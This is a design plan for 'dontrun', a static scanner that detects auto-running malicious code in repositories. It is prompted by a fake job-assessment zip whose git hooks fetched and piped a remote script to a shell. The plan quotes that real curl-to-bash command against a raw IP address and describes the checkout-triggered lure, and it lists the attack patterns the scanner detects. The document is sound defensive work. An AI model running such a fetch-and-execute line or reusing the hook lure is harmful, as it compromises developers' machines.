# dontrun plan

## Why

On 2026-12-22 an Upwork client hiring a "Python Backend Engineer" sent an
"assessment" zip that was malware in the Contagious Interview style:

- `.git/hooks/post-checkout` and `.git/hooks/pre-commit` ran
  `curl -sL 'http://13.141.18.63:8080/files/425/425m' | bash` in the
  background, or a Windows variant piped to `cmd.exe` (URL ending `425w`),
  chosen by `$OSTYPE`.
- `Assessment.md` on `main` was empty. The real brief sat on an `assessment`
  branch, so reading it meant running `git checkout assessment`, which fired
  the hook.
- The rest was a plausible FastAPI "Task Management API" starter with Docker,
  Kubernetes, Terraform and CI files.

Existing tools miss parts of this. guarddog scans PyPI and npm packages but not
`.git/hooks`. contagious-interview-shield targets this attack but is small and
new. dontrun is a static scanner that borrows from both, with credit.

## What it does

`dontrun <folder or .zip>` reads the input without running anything. It
reports every place where code could run on its own when you open, install,
test or commit the project. Each finding has a severity, file, line, rule id
and reason.

Exit codes: 0 means clean, 1 means warnings, 2 means at least one critical
finding, 3 means dontrun couldn't scan the target. Usage errors also exit 3,
not argparse's usual 2, so they never look like a critical finding. Output is text by default, or JSON with `--json`.

dontrun does not run samples. For that, use ANY.RUN, Hybrid Analysis or
VirusTotal.

## Design rules

1. Never call the `git` binary on a scanned repo. `.git/config` can set
   `core.fsmonitor`, which runs on `git status`, or `core.pager`, which runs on
   `git log` and `git show`. dontrun reads `.git` with dulwich, and only with
   its object and config readers. dulwich's commit functions run pre-commit
   and commit-msg hooks too.
2. Read zips in place without extracting them. Defaults: 50 MB per file,
   500 MB total, 100,000 entries, and a maximum compression ratio of 100:1.
   Flags can raise each limit. Skip entries with `../` paths, absolute paths
   or symlinks, and report them as findings.
3. Dependencies are the stdlib plus dulwich.
4. Every check reads through one read-only `FileTree` interface, so a folder,
   a zip and a git ref look the same to it.

## Checks

- Git: hooks that aren't the stock `.sample` files. In `.git/config`, the keys
  `core.fsmonitor`, `core.hooksPath`, `core.pager`, `core.sshCommand`,
  `filter.*`, `diff.*.textconv` and aliases starting with `!`. Also
  `.gitattributes` and `.gitmodules`.
- Git branches: run every check on every branch and tag.
- Editors: `.vscode/tasks.json` with `runOn: folderOpen`, interpreter paths in
  `.vscode/settings.json` that point inside the repo, `postCreateCommand` in
  `.devcontainer`, and `.idea` run configurations.
- AI agents: hooks in `.claude/settings.json`, `.mcp.json` and `.cursor/`.
- JavaScript: `preinstall`, `postinstall` and `prepare` scripts in
  `package.json`, dependencies from git URLs or tarballs, and `.npmrc`.
- Python: `setup.py`, build hooks in `pyproject.toml`, `conftest.py`, `*.pth`,
  `sitecustomize.py`, and requirements files with custom index URLs.
- Shell and build: `Makefile`, `.envrc`, `Dockerfile`, and docker-compose
  volumes that mount the home folder.
- Content of all text files: curl or wget piped to a shell, URLs with raw IP
  addresses, long base64 strings that decode, eval or exec of decoded text,
  and lines padded with whitespace to push code off-screen.
- File types: fonts or images whose bytes don't match their extension.

## Layout

```
src/dontrun/
  cli.py          # argparse, exit codes
  tree.py         # FileTree protocol, DirTree, ZipTree
  finding.py      # Finding(severity, path, line, rule_id, reason)
  report.py       # text and JSON output
  checks/
    __init__.py   # check registry
    git_hooks.py
    git_config.py
tests/
  fixtures/upwork_defanged/
```

A check is a function that takes a `FileTree` and returns findings. The
registry lists the checks. Branch scanning builds one `FileTree` per ref and
runs the same list.

## Test fixture

The defanged copy of the Upwork repo is stored as plain files, because git
won't commit a nested `.git` folder and a committed malware-shaped zip gets
flagged. A pytest fixture writes the `.git` folder into a temp directory or an
in-memory zip at test time. Its hooks point at `http://203.0.113.1/payload`
(TEST-NET-3, an address reserved for documentation). Milestone 3 adds the
empty `Assessment.md` on `main` and the brief on an `assessment` branch.

## Milestones

1. Skeleton: project setup, `FileTree` for folders and zips, the finding
   model, text and JSON output, and the git hook and git config checks. Done
   when dontrun reports the defanged fixture as critical and exits 2.
2. `.gitattributes` and `.gitmodules`, then editor, AI agent, JavaScript and
   Python checks. Hooks shipped in `.git/hooks` stay critical, but committed
   hook folders (`core.hooksPath`, `.husky`) are reported only when a hook
   looks suspicious, because husky is everywhere. A VS Code setting that
   points at a program is critical only when the project ships that file.
3. Branch and tag scanning with dulwich. dulwich parses pack indexes,
   commits, trees and tags. dontrun inflates objects and applies deltas
   itself, with size, depth and total limits, because a pack can declare a
   huge object in a few bytes. It checks every object's SHA-1, so a forged
   store can't build cycles. Findings already in the working tree aren't
   repeated per branch, and branch-only findings that differ only in line or
   snippet are merged.
4. Content patterns, fake file types, and the borrowed indicator list.
5. Release: a README telling the Upwork story, `uv tool install` and pipx
   instructions, CI, PyPI (also reserve `dont-run`), and making the GitHub
   repo public.

## Tooling

Python 3.12+, uv, pytest, ruff, and pyright in strict mode.

## Licensing and credit

Apache 2.0. A `NOTICE` file credits aldian/contagious-interview-shield (for
`ioc_db.py`) and DataDog/guarddog (for rules). Borrowed files keep their
original headers.

## Repo

Local: `~/Documents/OpenSource/dontrun`. GitHub: `wubeZ/dontrun`, private
until the release milestone.
